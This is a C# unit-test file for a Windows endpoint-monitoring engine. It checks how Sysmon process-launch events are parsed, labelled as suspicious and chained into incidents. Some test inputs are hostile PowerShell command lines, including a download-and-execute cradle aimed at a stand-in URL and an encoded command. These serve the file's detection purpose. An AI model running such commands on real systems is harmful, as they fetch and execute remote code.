using GhostFence.Engine;

namespace GhostFence.Tests;

public sealed class SysmonTests
{
    private static readonly DateTime T0 = new(2026, 12, 20, 10, 0, 0, DateTimeKind.Utc);

    private static string Launch(string image, string cmd, string rec = "42", string user = @"PC\bob", string hashes = "MD5=AA,SHA256=abcdef0123") => $"""
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System><EventID>1</EventID><Channel>Microsoft-Windows-Sysmon/Operational</Channel>
            <EventRecordID>{rec}</EventRecordID><TimeCreated SystemTime="2026-12-20T10:00:00.000Z"/></System>
          <EventData>
            <Data Name="Image">{image}</Data><Data Name="CommandLine">{System.Security.SecurityElement.Escape(cmd)}</Data>
            <Data Name="User">{user}</Data><Data Name="Hashes">{hashes}</Data>
          </EventData>
        </Event>
        """;

    [Theory]
    [InlineData(@"C:\Windows\System32\notepad.exe", "notepad.exe a.txt")]
    [InlineData(@"C:\Program Files\App\app.exe", "app.exe --quiet")]
    public void Ordinary_launches_are_dropped_before_storage(string image, string cmd) =>
        Assert.Null(EventMap.Parse(Launch(image, cmd)));

    [Theory]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=", "launch_encoded_command")]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -nop -c IEX (New-Object Net.WebClient).DownloadString('http://x/y')", "launch_suspicious_command")]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -w hidden -f a.ps1", "launch_suspicious_command")]
    [InlineData(@"C:\Users\bob\AppData\Local\Temp\x.exe", "x.exe", "launch_from_user_writable_path")]
    public void Interesting_launches_are_kept_with_the_reason_as_their_action(string image, string cmd, string label)
    {
        var item = EventMap.Parse(Launch(image, cmd))!;
        Assert.Equal(label, item.Obs.Action);
        Assert.Equal(Category.Event, item.Obs.Category);
        Assert.Equal(Area.Process, item.Hint);
        Assert.Null(item.Finding);                       // an incident decides, not a per-event alert
        Assert.Equal(image, item.Obs.ExecutablePath);
        Assert.Equal(cmd, item.Obs.CommandLine);
        Assert.Equal("ABCDEF0123", item.Obs.Hash);       // SHA256 only, same case as FileInspector hashes
    }

    [Fact]
    public void Launch_event_and_new_autorun_for_the_same_file_become_one_incident_with_the_chain()
    {
        using var t = new TempStore();
        var s = t.Store;
        var exe = @"C:\Users\bob\AppData\Local\Temp\x.exe";
        s.Insert(EventMap.Parse(Launch(exe, "x.exe"))!.Obs);
        var obs = new Observation("test", Category.Autorun, "seen", "autorun:x", T0.AddMinutes(1)) { ExecutablePath = exe, Hash = "ABCDEF0123", SignatureStatus = "Unsigned" };
        Findings.Reconcile(s, [new Finding("autorun:x", Category.Autorun, FindingClass.NewUnsigned, true,
            ["new_entity", "persistence", "unsigned", "user_writable_path"], obs)], [], T0.AddMinutes(1));

        var alert = Assert.Single(Incidents.Refresh(s, T0.AddMinutes(2)));
        Assert.Equal(2, alert.Members.Count);
        Assert.Contains("chain_launch_then_persistence", alert.Chains);
        Assert.Contains("launch_from_user_writable_path", alert.Factors);
    }

    [Fact]
    public async Task Missing_sysmon_is_a_health_line_not_an_error()
    {
        // The channel is unreadable here (not installed, stopped, or not elevated): the source must report it, not throw.
        var bus = new HintBus();
        using var src = new EventLogSource(bus);
        src.Start();
        var health = (await bus.NextAsync(TimeSpan.FromMilliseconds(50), TimeSpan.FromMilliseconds(200), CancellationToken.None)).Health;
        Assert.Contains(health, h => h.Item1.Contains("Sysmon", StringComparison.OrdinalIgnoreCase));
    }
}
